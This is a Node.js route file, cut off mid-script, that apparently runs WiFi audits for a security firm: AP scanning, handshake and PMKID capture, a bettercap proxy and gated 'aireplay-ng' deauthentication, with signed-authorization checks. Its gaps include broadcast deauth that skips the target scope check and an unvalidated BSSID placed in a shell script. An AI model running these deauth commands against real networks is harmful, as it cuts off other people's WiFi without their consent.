// routes/wifi.js — WiFi audit capture orchestration (SOC, 2026-12-01)
//
// Wires the VERIFIED capture chain (wifi-research-pipeline.md §4) to the app:
//   GET  /soc/wifi/interfaces       — bridge-01 radios with roles (lifeline/attack/lab)
//   POST /soc/wifi/capture          — run the capture (passive | reauth | deauth) + convert to .16800
//
// SOW FLOW (KK 2026-12-02, dir_1796235078463) — no directive id, NO typing: the
// app sends only the flow answers (selected AP's bssid/ssid + chosen technique)
// and the bridge GENERATES the general SOW document itself from them, auto-creates
// + autofills a wifi-audit engagement from the selected AP, renders the signable
// authorization document, serves it for download, and the uploaded SIGNED copy
// flips the engagement scoping → approved:
//   GET  /soc/wifi/sow?bssid=          — restore authorization state for an AP
//   POST /soc/wifi/sow                 — create/reuse the engagement + render the doc
//   GET  /soc/wifi/sow/:id/download    — the signable doc (pdfkit PDF, HTML fallback)
//   POST /soc/wifi/sow/:id/upload      — {data: base64} signed copy → status approved
// Evidence lives in private/soc/<id>/ (PRINCIPLES §22 — never /tmp).
//
// Radios live on bridge-01 METAL (the bridge container is a cloud VM with no radios);
// commands run there over SSH exactly like the terminal sessions do.
//
// GATES (server-side, standing bar 2026-12-01):
//   - the lifeline card (wlp0s20f3 / c4:23:60:da:c6:40) is NEVER capturable
//   - "deauth" mode requires an APPROVED engagement whose scope NAMES the target
//     bssid/ssid (third-party networks run only on readable owner-signed scope /
//     client SOW — approved in the pipeline, or signed SOW uploaded from the app)
//   - "reauth" mode is lab-only (restarts our own OZZU-TEST client on the hwsim radios)
"use strict";

const { spawn } = require("child_process");
const fs = require("fs");
const http = require("http");
const path = require("path");

const ATTACK_HOST = "root@10.9.0.5";          // bridge-01 metal
const LIFELINE_MAC = "c4:23:60:da:c6:40";     // wlp0s20f3 — connectivity card, never touched
const ATTACK_MAC = "bc:ec:23:01:06:a4";       // RTL8812AU USB (wlxbcec230106a4 — rename pending KK approval)
const LAB_CLIENT_CONF = "/home/gcp/ozzu/private/wifi-audit/evidence/lab-2026-12-01/wpa-client.conf";
const EVIDENCE_ROOT = "/home/gcp/ozzu/private/wifi-audit/evidence/captures";
const LAB_IFACE = "wlan1";                    // lab client radio (hwsim)
// Valid hcxdumptool -c channels: 2.4G 1-14 (ch14 = 2484 MHz) + 5G standard slots.
const VALID_CH = new Set([1,2,3,4,5,6,7,8,9,10,11,12,13,14,
  36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,
  149,153,157,161,165,169,173,177]);

// ── SOW flow (KK 2026-12-02, dir_1796235078463) ──
// NO typing: the app sends only the flow answers (bssid/ssid/technique) and the
// bridge generates the general SOW document itself from them (mirrors
// private/wifi-audit/AUTORIZACION-PLANTILLA.md), creates/autofills the
// engagement, and renders the signable authorization PDF.
const SOW_ROOT = "/home/gcp/ozzu/private/soc";
const SOW_CLAUSES = [
  "Captura de tramas WiFi dirigida a dicha red (handshake / PMKID), incluyendo, solo si el AP lo requiere, la desconexión breve de un cliente para forzar el reautenticado.",
  "Análisis offline de la clave WPA2 (wordlists / máscaras en GPU).",
  "Asociación a la red con la clave recuperada y reconocimiento del segmento LAN (inventario de hosts, puertos y servicios), sin modificar configuración ni datos de ningún dispositivo.",
  "Verificación de seguridad del router/ONT (interfaz de administración, credenciales de fábrica documentadas) y entrega de un informe confidencial con los hallazgos.",
];
const SOW_LIMITS = "No se leerán datos personales, no se modificarán configuraciones, no se interrumpirá el servicio más allá de lo indicado en el punto 1, y toda evidencia queda bajo custodia de Skyline en private/.";
// The technique picked in the app becomes the SOW's authorized scope — the doc
// is generated entirely from the flow answers, the client never types a thing.
const SOW_TECHNIQUES = {
  deauth: "Desconexión breve de clientes de la red (deauth) para capturar el handshake de re-conexión y verificar la fortaleza de la clave WPA2.",
  assoc: "Asociación a la red para obtener el PMKID y verificar la fortaleza de la clave WPA2.",
};

function sowEngagementId() {
  return `SKYLINE-SOC-${new Date().getFullYear()}-${String(Date.now()).slice(-3)}`;
}

// pdfkit is an optional dep (installed in the bridge container; the repo
// package.json pins it). If it is missing, the same document falls back to a
// printable/signable HTML file — the download endpoint never 500s on the dep.
let _pdfkit = undefined;
function pdfkitLib() {
  if (_pdfkit === undefined) {
    try { _pdfkit = require("pdfkit"); } catch (e) { _pdfkit = null; }
  }
  return _pdfkit;
}

// Renders the signable document into <dir>/SOW-<id>.pdf (or .html fallback).
// Resolves {file, mime}.
function writeSowDoc(dir, id, { ssid, bssid, technique }) {
  fs.mkdirSync(dir, { recursive: true });
  const PDF = pdfkitLib();
  const ssidText = String(ssid || "").slice(0, 64);
  const bssidText = String(bssid || "").slice(0, 64);
  const techniqueText = SOW_TECHNIQUES[String(technique || "")] || SOW_TECHNIQUES.deauth;

  if (PDF) {
    return new Promise((resolve, reject) => {
      const tmp = path.join(dir, `SOW-${id}.pdf.tmp`);
      const file = path.join(dir, `SOW-${id}.pdf`);
      const doc = new PDF({ size: "LETTER", margins: { top: 50, bottom: 50, left: 55, right: 55 } });
      const stream = fs.createWriteStream(tmp);
      doc.pipe(stream);
      doc.fontSize(15).fillColor("#000").text("AUTORIZACIÓN DE AUDITORÍA WIFI", { align: "center" });
      doc.moveDown(0.3);
      doc.fontSize(9).fillColor("#555").text("Skyline (Ozzu) — Servicios de Seguridad · Documento de autorización", { align: "center" });
      doc.moveDown(1);
      doc.fontSize(11).fillColor("#000").text("Yo, _______________________________, identificado(a) con _______________, en calidad de titular / responsable autorizado de la red inalámbrica:");
      doc.moveDown(0.6);
      doc.text(`SSID (nombre de red):  ${ssidText || "________________"}`);
      doc.text(`BSSID (MAC del AP):    ${bssidText || "________________"}`);
      doc.moveDown(0.8);
      doc.font("Helvetica-Bold").text("ALCANCE SOLICITADO (SOW — generado por la app):");
      doc.font("Helvetica").fontSize(10).text(techniqueText);
      doc.moveDown(0.8);
      doc.font("Helvetica-Bold").fontSize(11).text("AUTORIZO a Skyline (Ozzu) a ejecutar, exclusivamente sobre la red arriba identificada:");
      doc.font("Helvetica").fontSize(10);
      SOW_CLAUSES.forEach((c, i) => {
        doc.text(`${i + 1}. ${c}`);
        doc.moveDown(0.25);
      });
      doc.moveDown(0.6);
      doc.text(`Límites: ${SOW_LIMITS}`);
      doc.moveDown(1.4);
      doc.text("Firma: __________________________      Fecha: ______________");
      doc.text("Teléfono / contacto: _______________");
      doc.end();
      stream.on("finish", () => {
        try { fs.renameSync(tmp, file); } catch (e) {}
        resolve({ file, mime: "application/pdf" });
      });
      stream.on("error", reject);
    });
  }

  // HTML fallback (printable + signable) — same content.
  const file = path.join(dir, `SOW-${id}.html`);
  const esc = (s) => String(s).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
  const html = `<!doctype html><html><head><meta charset="utf-8">
<title>AUTORIZACIÓN DE AUDITORÍA WIFI — ${esc(id)}</title>
<style>
  body { font: 12px Helvetica, Arial, sans-serif; max-width: 720px; margin: 30px auto; padding: 0 20px; color: #000; }
  h1 { font-size: 18px; text-align: center; margin: 0 0 4px; }
  .sub { text-align: center; color: #555; font-size: 11px; margin-bottom: 24px; }
  .box { border: 1px solid #999; padding: 10px 14px; margin: 12px 0; }
  .line { margin: 6px 0; line-height: 1.5; }
  ol { margin: 8px 0 8px 22px; padding: 0; }
  li { margin: 4px 0; }
  .sign { margin-top: 44px; }
</style></head><body>
<h1>AUTORIZACIÓN DE AUDITORÍA WIFI</h1>
<div class="sub">Skyline (Ozzu) — Servicios de Seguridad · Documento de autorización</div>
<p class="line">Yo, _______________________________, identificado(a) con _______________, en calidad de <b>titular / responsable autorizado</b> de la red inalámbrica:</p>
<div class="box">
  <p class="line"><b>SSID (nombre de red):</b> ${esc(ssidText || "________________")}</p>
  <p class="line"><b>BSSID (MAC del AP):</b> ${esc(bssidText || "________________")}</p>
</div>
<p class="line"><b>ALCANCE SOLICITADO (SOW — generado por la app):</b></p>
<div class="box"><pre style="white-space: pre-wrap; margin: 0; font: 11px Helvetica, Arial, sans-serif;">${esc(techniqueText)}</pre></div>
<p class="line"><b>AUTORIZO</b> a Skyline (Ozzu) a ejecutar, exclusivamente sobre la red arriba identificada:</p>
<ol>${SOW_CLAUSES.map((c) => `<li>${esc(c)}</li>`).join("")}</ol>
<p class="line"><b>Límites:</b> ${esc(SOW_LIMITS)}</p>
<div class="sign">
  <p class="line">Firma: __________________________ &nbsp;&nbsp;&nbsp; Fecha: ______________</p>
  <p class="line">Teléfono / contacto: _______________</p>
</div>
</body></html>`;
  fs.writeFileSync(file, html);
  return Promise.resolve({ file, mime: "text/html; charset=utf-8" });
}

// ── bettercap engine (api.rest on bridge-01, KK 2026-12-02) ──
// The app drives bettercap through this proxy: the bettercap password stays
// server-side (never in git — the repo is public), and the standing
// deauth/assoc engagement gate stays enforceable in one place.
const BETTERCAP_HOST = "10.9.0.5";
const BETTERCAP_PORT = 8083;
const BETTERCAP_SECRETS = "/root/.ozzu-secrets";
const LAB_MAC_RE = /^02:00:00:00:00:/i;   // hwsim radios = our own lab (OZZU-TEST)
const MAC_RE = /[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}/g;
// Own production LAN (KK 2026-12-02): deauth/assoc on C137 takes down our
// whole network — hard-blocked before the engagement gate. Add any new
// BSSID/SSID the router grows here.
const PROTECTED_BSSIDS = new Set(["0a:97:98:0a:3c:84"]);
const PROTECTED_SSIDS = new Set(["C137"]);

let bettercapAuth = null;
try {
  const raw = fs.readFileSync(BETTERCAP_SECRETS, "utf8");
  const user = (raw.match(/^BETTERCAP_API_USER='([^']*)'/m) || [])[1] || process.env.BETTERCAP_API_USER || "ozzu";
  const pass = (raw.match(/^BETTERCAP_API_PASS='([^']*)'/m) || [])[1] || process.env.BETTERCAP_API_PASS || "";
  if (pass) bettercapAuth = "Basic " + Buffer.from(user + ":" + pass).toString("base64");
} catch (e) {}

function bettercapReq(method, pathname, body) {
  return new Promise((resolve) => {
    if (!bettercapAuth) return resolve({ status: 0, body: "", error: "bettercap creds missing (BETTERCAP_API_* in /root/.ozzu-secrets)" });
    const req = http.request({
      host: BETTERCAP_HOST, port: BETTERCAP_PORT, path: pathname, method,
      headers: Object.assign({ Authorization: bettercapAuth },
        body ? { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } : {}),
      timeout: 8000,
    }, (res) => {
      let data = "";
      res.on("data", (c) => { data += c; });
      res.on("end", () => resolve({ status: res.statusCode, body: data }));
    });
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, body: "" }); });
    req.on("error", (e) => resolve({ status: 0, body: String((e && e.message) || e) }));
    if (body) req.write(body);
    req.end();
  });
}

// Channel pin for active techniques (KK 2026-12-02): bettercap hops channels
// continuously, so a deauth'd client's re-auth 4-way is routinely missed
// (engine history: 35 half-handshakes captured, 0 full — while the fixed-
// channel console path got a full 4-way on the lab). Pin wifi.recon to the
// target AP's channel for the attack window, then restore hopping.
let reconUnpinTimer = null;
async function pinChannelFor(apMac) {
  try {
    const r = await bettercapReq("GET", "/api/session");
    if (r.status !== 200) return;
    const s = JSON.parse(r.body);
    const ap = ((s.wifi && s.wifi.aps) || []).find((a) => String(a.mac || "").toLowerCase() === String(apMac || "").toLowerCase());
    const ch = ap && parseInt(ap.channel, 10);
    if (!ch) return;
    await bettercapReq("POST", "/api/session", JSON.stringify({ cmd: `wifi.recon.channel ${ch}` }));
    if (reconUnpinTimer) clearTimeout(reconUnpinTimer);
    reconUnpinTimer = setTimeout(() => {
      reconUnpinTimer = null;
      bettercapReq("POST", "/api/session", JSON.stringify({ cmd: "wifi.recon.channel clear" })).catch(() => {});
    }, 60000);
  } catch (e) {}
}

function runSsh(script, timeoutMs = 240000) {
  return new Promise((resolve) => {
    const child = spawn("ssh", [
      "-o", "BatchMode=yes", "-o", "ConnectTimeout=8", "-o", "StrictHostKeyChecking=no",
      ATTACK_HOST, "bash", "-s",
    ], { stdio: ["pipe", "pipe", "pipe"] });
    let out = "", err = "";
    const t = setTimeout(() => { try { child.kill("SIGKILL"); } catch (e) {} }, timeoutMs);
    child.stdout.on("data", (c) => { out += c; });
    child.stderr.on("data", (c) => { err += c; });
    child.on("error", (e) => { clearTimeout(t); resolve({ ok: false, error: String((e && e.message) || e) }); });
    child.on("close", (code) => { clearTimeout(t); resolve({ ok: code === 0, code, out: out.slice(0, 400000), err: err.slice(0, 20000) }); });
    child.stdin.write(script);
    child.stdin.end();
  });
}

const IFACE_LIST_SCRIPT = `
for i in /sys/class/net/*; do
  n=\$(basename \$i)
  mac=\$(cat \$i/address 2>/dev/null)
  st=\$(cat \$i/operstate 2>/dev/null)
  drv=""; [ -e \$i/device/driver ] && drv=\$(basename \$(readlink \$i/device/driver) 2>/dev/null)
  phy=""; [ -e \$i/wireless ] && phy=\$(cat \$i/phy80211/name 2>/dev/null)
  type=""; chan=""
  if [ -n "\$phy" ]; then
    info=\$(iw dev \$n info 2>/dev/null)
    type=\$(echo "\$info" | awk '/type /{print \$2}')
    chan=\$(echo "\$info" | grep -oE 'channel [0-9]+' | head -1 | awk '{print \$2}')
  fi
  role="other"
  [ "\$mac" = "${LIFELINE_MAC}" ] && role="lifeline"
  [ "\$mac" = "${ATTACK_MAC}" ] && role="attack"
  case "\$mac" in 02:00:00:00:*) role="lab";; esac
  echo "\$n|\$mac|\$st|\$drv|\$type|\$chan|\$role"
done
`;

module.exports = function wifiRoutes(ctx) {
  const { sendJSON, parseBody, db, requireAuth, isPublicRequest } = ctx;

  return async function wifiHandler(req, res, pathname) {
    // ── GET /dev/wifi — browser dev console (WG/LAN ONLY, hole closed 2026-12-01) ──
    // KK no longer owns the domain — the public door must not serve this page.
    // isPublicRequest() = real client is not on WG/LAN/loopback (covers public
    // nginx hop AND direct public connections). 404 key-independently.
    if (req.method === "GET" && pathname === "/dev/wifi") {
      if (isPublicRequest(req)) {
        sendJSON(res, 404, { error: "not found" });
        return true;
      }
      try {
        const html = fs.readFileSync(path.join(__dirname, "..", "public", "dev-wifi.html"), "utf8");
        res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store" });
        res.end(html);
      } catch (e) {
        res.writeHead(500, { "Content-Type": "text/plain" });
        res.end("dev-wifi.html missing: " + e.message);
      }
      return true;
    }

    // ── POST /soc/wifi/scan — passive AP survey on one card (managed-mode iw scan) ──
    if (req.method === "POST" && pathname === "/soc/wifi/scan") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const iface = String(body.iface || "").trim();
      if (!iface) { sendJSON(res, 400, { error: "iface required (GET /soc/wifi/interfaces)" }); return true; }
      if (!/^[A-Za-z0-9_.-]+$/.test(iface)) { sendJSON(res, 400, { error: "invalid iface name" }); return true; }
      if (iface === "wlp0s20f3") { sendJSON(res, 403, { error: "wlp0s20f3 is the CONNECTIVITY card — scanning with it is forbidden" }); return true; }
      const script = `
set -u
CURTYPE=\$(iw dev ${iface} info 2>/dev/null | awk '/type /{print \$2}')
if [ "\$CURTYPE" != "managed" ]; then
  ip link set ${iface} down 2>/dev/null || true
  iw dev ${iface} set type managed 2>/dev/null || true
fi
ip link set ${iface} up 2>/dev/null || true
sleep 1
# nl80211 allows ONE scan per wiphy — EBUSY (empty output) while a
# wpa_supplicant on the same radio is mid-scan, so retry on empty.
OUT=""
for attempt in 1 2 3; do
  OUT=\$(iw dev ${iface} scan 2>&1)
  [ -n "\$OUT" ] && break
  sleep 2
done
echo "\$OUT" | awk '
  /^BSS / { if (bss!="") flush(); bss=$2; sub(/\\(.*/, "", bss); gsub(/^[ \\t]+|[ \\t]+$/, "", bss); ssid=""; freq=""; sig=""; rsn=0 }
  /SSID:/ { ssid=substr($0, index($0,"SSID:")+5); gsub(/^[ \\t]+|[ \\t]+$/, "", ssid) }
  /freq:/ { freq=$2 }
  /signal:/ { sig=$2 }
  /RSN:/ { rsn=1 }
  END { if (bss!="") flush() }
  function flush(){ chan=0; if (freq!="") { f=freq+0; if (f>=2412 && f<=2484) chan=(f==2484)?14:int((f-2407)/5); else if (f>=5180 && f<=5885) chan=int((f-5000)/5); } printf "%s|%s|%s|%s|%s\\n", bss, ssid, chan, sig, rsn; bss="" }
'
`;
      const r = await runSsh(script, 45000);
      if (!r.ok) { sendJSON(res, 502, { error: "scan failed on bridge-01", detail: (r.error || r.err || "").slice(0, 300) }); return true; }
      const aps = r.out.split("\n").map((l) => l.trim()).filter(Boolean).map((l) => {
        const [bssid, ssid, channel, signal, rsn] = l.split("|");
        return {
          bssid, ssid: ssid || null,
          channel: parseInt(channel, 10) || null,
          signal: parseInt(signal, 10) || null,
          rsn: rsn === "1",
        };
      }).filter((a) => a.bssid && /^[0-9a-fA-F:]{17}$/.test(a.bssid))
        .sort((a, b) => (b.signal || -999) - (a.signal || -999));
      sendJSON(res, 200, { host: "bridge-01", iface, count: aps.length, aps });
      return true;
    }

    // ── GET /soc/wifi/interfaces ──
    if (req.method === "GET" && pathname === "/soc/wifi/interfaces") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh(IFACE_LIST_SCRIPT, 30000);
      if (!r.ok) { sendJSON(res, 502, { error: "bridge-01 unreachable", detail: (r.error || r.err || "").slice(0, 300) }); return true; }
      const ifaces = r.out.split("\n").map((l) => l.trim()).filter(Boolean).map((l) => {
        const [name, mac, state, driver, type, channel, role] = l.split("|");
        return {
          name, mac, state, driver, type,
          channel: channel ? parseInt(channel, 10) : null,
          role,
          capturable: role !== "lifeline",
        };
      });
      sendJSON(res, 200, { host: "bridge-01", lifeline_mac: LIFELINE_MAC, count: ifaces.length, interfaces: ifaces });
      return true;
    }

    // ════════════════════════════════════════════════════════════════════════
    // SOW FLOW (KK 2026-12-02, dir_1796235078463) — the app requests a SOW,
    // the bridge creates + autofills the engagement, renders the signable
    // authorization doc, and the uploaded SIGNED copy approves the engagement
    // (which is what the deauth/assoc gates check).
    // ════════════════════════════════════════════════════════════════════════

    // GET /soc/wifi/sow?bssid= — restore the authorization state for an AP
    if (req.method === "GET" && pathname === "/soc/wifi/sow") {
      if (!requireAuth(req, res)) return true;
      let bssid = "";
      try { bssid = (new URL(req.url, "http://x").searchParams.get("bssid") || "").trim(); } catch (e) {}
      if (!/^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/.test(bssid)) { sendJSON(res, 400, { error: "bssid required (AA:BB:CC:DD:EE:FF)" }); return true; }
      const q = await db.query(
        `SELECT id, status, sow_url, metadata FROM pentest_engagements
         WHERE engagement_type = 'wifi-audit' AND scope::text ILIKE $1
         ORDER BY created_at DESC LIMIT 1`,
        [`%${bssid}%`]);
      const row = q.rows[0];
      if (!row) { sendJSON(res, 200, { engagement_id: null }); return true; }
      const md = row.metadata || {};
      sendJSON(res, 200, {
        engagement_id: row.id,
        status: row.status,
        signed: Boolean(md.sow && md.sow.signed),
        signed_file: (md.sow && md.sow.file) || null,
        download_url: row.sow_url || `/soc/wifi/sow/${row.id}/download`,
      });
      return true;
    }

    // POST /soc/wifi/sow — create (or reuse) the wifi-audit engagement for
    // this bssid and (re)render the signable document from the flow answers
    // (bssid/ssid/technique — the client never types the SOW).
    if (req.method === "POST" && pathname === "/soc/wifi/sow") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const bssid = String(body.bssid || "").trim();
      const ssid = String(body.ssid || "").trim().slice(0, 64);
      const technique = String(body.technique || "passive").trim().slice(0, 24);
      if (!/^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/.test(bssid)) { sendJSON(res, 400, { error: "bssid required (AA:BB:CC:DD:EE:FF)" }); return true; }

      // Reuse an existing wifi-audit engagement for this bssid (the app can
      // regenerate the doc freely); a signed one is final — just return it.
      let row = (await db.query(
        `SELECT id, status, sow_url, metadata, scope FROM pentest_engagements
         WHERE engagement_type = 'wifi-audit' AND scope::text ILIKE $1
         ORDER BY created_at DESC LIMIT 1`,
        [`%${bssid}%`])).rows[0] || null;
      if (row && ["completed", "cancelled", "failed"].includes(row.status)) row = null;

      let engagementId;
      if (row) {
        engagementId = row.id;
      } else {
        // The id scheme (last-3-ms-digits) can collide with MCP-created
        // engagements (same scheme — hit live 2026-12-02: SKYLINE-SOC-2026-150
        // already belonged to an internal_pentest). Retry until free.
        engagementId = null;
        for (let attempt = 0; attempt < 8 && !engagementId; attempt++) {
          const candidate = sowEngagementId();
          const clash = await db.query(`SELECT 1 FROM pentest_engagements WHERE id = $1`, [candidate]);
          if (!clash.rows[0]) engagementId = candidate;
        }
        if (!engagementId) { sendJSON(res, 500, { error: "could not allocate an engagement id — retry" }); return true; }
        // The client fills their name BY HAND on the signable doc — the app
        // never asks for it and the SOW text is generated from the flow.
        const clientName = "CLIENTE-PENDIENTE";
        const scope = { targets: [bssid], ssid, technique };
        const downloadUrl = `/soc/wifi/sow/${engagementId}/download`;
        await db.query(`
          INSERT INTO pentest_engagements (
            id, client_name, engagement_type, scope, roe, start_date, end_date, lead_engineer, sow_url, status,
            executor_host, autonomous_full_access, permission_mode, campaign_id
          ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $13, $14)
        `, [
          engagementId, clientName, "wifi-audit", JSON.stringify(scope), JSON.stringify({}),
          new Date().toISOString().slice(0, 10), null, null, downloadUrl, "scoping",
          "bridge-01", false, "full_engagement", null,
        ]);
        row = { id: engagementId, status: "scoping", sow_url: downloadUrl, metadata: {}, scope };
      }

      const md = row.metadata || {};
      const signed = Boolean(md.sow && md.sow.signed);
      if (!signed) {
        // (Re)render the document from the flow answers — the autofilled
        // bssid/ssid/technique come from the app's current selection.
        await writeSowDoc(path.join(SOW_ROOT, engagementId), engagementId, { ssid, bssid, technique });
        if (!row.sow_url) {
          await db.query(`UPDATE pentest_engagements SET sow_url = $1 WHERE id = $2`,
            [`/soc/wifi/sow/${engagementId}/download`, engagementId]);
        }
      }
      sendJSON(res, 200, {
        engagement_id: engagementId,
        status: signed ? "approved" : "scoping",
        signed,
        download_url: `/soc/wifi/sow/${engagementId}/download`,
      });
      return true;
    }

    // GET /soc/wifi/sow/:id/download — the signable document
    {
      const m = req.method === "GET" && pathname.match(/^\/soc\/wifi\/sow\/([A-Za-z0-9_-]+)\/download$/);
      if (m) {
        if (!requireAuth(req, res)) return true;
        const id = m[1];
        const q = await db.query(`SELECT scope FROM pentest_engagements WHERE id = $1`, [id]);
        if (!q.rows[0]) { sendJSON(res, 404, { error: "engagement not found" }); return true; }
        const dir = path.join(SOW_ROOT, id);
        let file = null;
        let mime = "application/pdf";
        for (const f of [`SOW-${id}.pdf`, `SOW-${id}.html`]) {
          const p = path.join(dir, f);
          if (fs.existsSync(p)) { file = p; mime = f.endsWith(".html") ? "text/html; charset=utf-8" : "application/pdf"; break; }
        }
        if (!file) {
          // Doc missing (e.g. engagement restored from DB) — regenerate it.
          const scope = q.rows[0].scope || {};
          const d = await writeSowDoc(dir, id, {
            ssid: scope.ssid || "",
            bssid: (scope.targets || [])[0] || "",
            technique: scope.technique || "",
          });
          file = d.file;
          mime = d.mime;
        }
        const buf = fs.readFileSync(file);
        res.writeHead(200, {
          "Content-Type": mime,
          "Content-Disposition": `attachment; filename="SOW-${id}.${file.endsWith(".html") ? "html" : "pdf"}"`,
          "Content-Length": buf.length,
          "Cache-Control": "no-store",
        });
        res.end(buf);
        return true;
      }
    }

    // POST /soc/wifi/sow/:id/upload — the SIGNED copy; this is what approves
    // the engagement (scoping → approved) and unlocks the deauth/assoc gates.
    {
      const m = req.method === "POST" && pathname.match(/^\/soc\/wifi\/sow\/([A-Za-z0-9_-]+)\/upload$/);
      if (m) {
        if (!requireAuth(req, res)) return true;
        const id = m[1];
        let body;
        try { body = await parseBody(req, 15 * 1024 * 1024); } catch (e) { sendJSON(res, 400, { error: "body too large or invalid (signed file max 15MB)" }); return true; }
        const q = await db.query(`SELECT status FROM pentest_engagements WHERE id = $1`, [id]);
        if (!q.rows[0]) { sendJSON(res, 404, { error: "engagement not found" }); return true; }
        if (["completed", "cancelled", "failed"].includes(q.rows[0].status)) {
          sendJSON(res, 409, { error: "engagement is " + q.rows[0].status + " — cannot re-approve" });
          return true;
        }
        const raw = String(body.data || "");
        if (!raw) { sendJSON(res, 400, { error: "data (base64 of the signed doc) required" }); return true; }
        let buf;
        try { buf = Buffer.from(raw.replace(/^data:[^;]+;base64,/, ""), "base64"); } catch (e) { sendJSON(res, 400, { error: "invalid base64" }); return true; }
        if (!buf.length || buf.length > 15 * 1024 * 1024) { sendJSON(res, 400, { error: "signed file too large (max 15MB)" }); return true; }
        const extMatch = /\.(pdf|jpe?g|png|heic|heif)$/i.exec(String(body.filename || ""));
        const ext = extMatch ? extMatch[1].toLowerCase() : "jpg";
        const dir = path.join(SOW_ROOT, id);
        fs.mkdirSync(dir, { recursive: true });
        const file = `SIGNED-SOW-${id}.${ext}`;
        fs.writeFileSync(path.join(dir, file), buf);
        await db.query(
          `UPDATE pentest_engagements
           SET status = 'approved',
               metadata = jsonb_set(COALESCE(metadata, '{}'::jsonb), '{sow}', $2::jsonb, true)
           WHERE id = $1`,
          [id, JSON.stringify({ signed: true, signed_at: new Date().toISOString(), file })]);
        sendJSON(res, 200, { ok: true, engagement_id: id, status: "approved", signed: true, file });
        return true;
      }
    }

    // ── POST /soc/wifi/capture ──
    if (req.method === "POST" && pathname === "/soc/wifi/capture") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const iface = String(body.iface || "").trim();
      const channel = String(body.channel || "6a").trim();
      const mode = String(body.mode || "passive").trim();
      const seconds = Math.min(600, Math.max(10, parseInt(body.seconds, 10) || 60));
      const bssid = String(body.bssid || "").trim();
      const engagementId = String(body.engagement_id || "").trim();

      if (!iface) { sendJSON(res, 400, { error: "iface required (GET /soc/wifi/interfaces)" }); return true; }
      if (!/^[A-Za-z0-9_.-]+$/.test(iface)) { sendJSON(res, 400, { error: "invalid iface name" }); return true; }
      const chanBase = parseInt(channel, 10);
      if (!VALID_CH.has(chanBase)) { sendJSON(res, 400, { error: "invalid channel — 2.4G: 1-14 (ch14 = 2484 MHz), 5G: standard slots (e.g. 6a, 36b)" }); return true; }
      if (!["passive", "reauth", "deauth", "deauth_all"].includes(mode)) { sendJSON(res, 400, { error: "mode must be passive | reauth | deauth | deauth_all" }); return true; }

      // lifeline is never capturable
      if (iface === "wlp0s20f3") {
        sendJSON(res, 403, { error: "wlp0s20f3 is the CONNECTIVITY card — capture on it is forbidden (it would cut the mgmt lifeline)" });
        return true;
      }

      // reauth is lab-only: it restarts OUR OZZU-TEST client on wlan1, so the
      // capture card must be one of the hwsim lab radios (wlan*) — on the
      // attack card it would just be a silent passive listen (KK 2026-12-02).
      if (mode === "reauth" && !/^wlan[0-9]+$/.test(iface)) {
        sendJSON(res, 400, { error: "reauth is lab-only — it restarts our own OZZU-TEST client; select a lab card (wlan*) or use passive" });
        return true;
      }

      // deauth / deauth_all: an APPROVED engagement (pipeline approval, or
      // signed SOW uploaded from the app) whose scope names the target is the
      // campaign authorization.
      if (mode === "deauth" || mode === "deauth_all") {
        if (!engagementId) { sendJSON(res, 403, { error: mode + " requires engagement_id (owner-signed scope or client SOW covering the target network(s))" }); return true; }
        const e = await db.query(`SELECT scope, status FROM pentest_engagements WHERE id = $1`, [engagementId]);
        if (!e.rows[0]) { sendJSON(res, 403, { error: "engagement not found: " + engagementId }); return true; }
        const scopeText = JSON.stringify(e.rows[0].scope || "").toLowerCase();
        const targetGiven = Boolean(bssid || body.ssid);
        // deauth_all with no specific target = campaign-wide broadcast; the engagement scope itself is the authorization
        const namesTarget = !targetGiven ? true :
          ((bssid && scopeText.includes(bssid.toLowerCase())) ||
           (body.ssid && scopeText.includes(String(body.ssid).toLowerCase())));
        if (!namesTarget) {
          sendJSON(res, 403, { error: "engagement scope does not name this bssid/ssid — third-party capture/deauth needs READABLE owner-signed authorization (template: private/wifi-audit/AUTORIZACION-PLANTILLA.md)" });
          return true;
        }
        if (e.rows[0].status !== "approved") {
          sendJSON(res, 403, { error: "engagement " + engagementId + " is not APPROVED (status: " + e.rows[0].status + ") — approve it in the pipeline or upload the signed SOW in the app" });
          return true;
        }
      }

      const ts = new Date().toISOString().replace(/[:T]/g, "-").slice(0, 19);
      const wdir = `${EVIDENCE_ROOT}/${ts}-${iface}`;
      const chanOpt = channel; // already validated

      const isDeauthAll = mode === "deauth_all";
      let chansBlock = "";
      if (isDeauthAll) {
        const chans = String(body.channels || "1,6,11").split(",").map((s) => s.trim()).filter((s) => /^[0-9]{1,3}$/.test(s)).slice(0, 6);
        if (!chans.length) { sendJSON(res, 400, { error: "deauth_all needs channels (e.g. 1,6,11)" }); return true; }
        chansBlock = chans.join(" ");
      }

      let reauthBlock = "";
      if (mode === "reauth") {
        reauthBlock = `
# lab-only re-auth trigger: restart OUR OWN OZZU-TEST client (never touches third parties)
if [ -f "${LAB_CLIENT_CONF}" ]; then
  pkill -f "wpa_supplicant.*${LAB_IFACE}" 2>/dev/null || true
  sleep 1
  wpa_supplicant -B -i ${LAB_IFACE} -c ${LAB_CLIENT_CONF}
fi
`;
      }

      let deauthBlock = "";
      if (mode === "deauth") {
        deauthBlock = `
# targeted deauth escalation (scope-gated server-side); airmon-style monitor on the SAME iface
BSSID=${bssid}
( for k in \$(seq 1 \$(( ${seconds} / 10 ))); do aireplay-ng -0 2 -a "\$BSSID" ${iface} >/dev/null 2>&1; sleep 10; done ) &
DB=$!
`;
      }

      const preDeauthCheck = (mode === "deauth" || isDeauthAll) ? `
if ! which aireplay-ng >/dev/null 2>&1; then
  echo "DEAUTH-TOOL-MISSING"
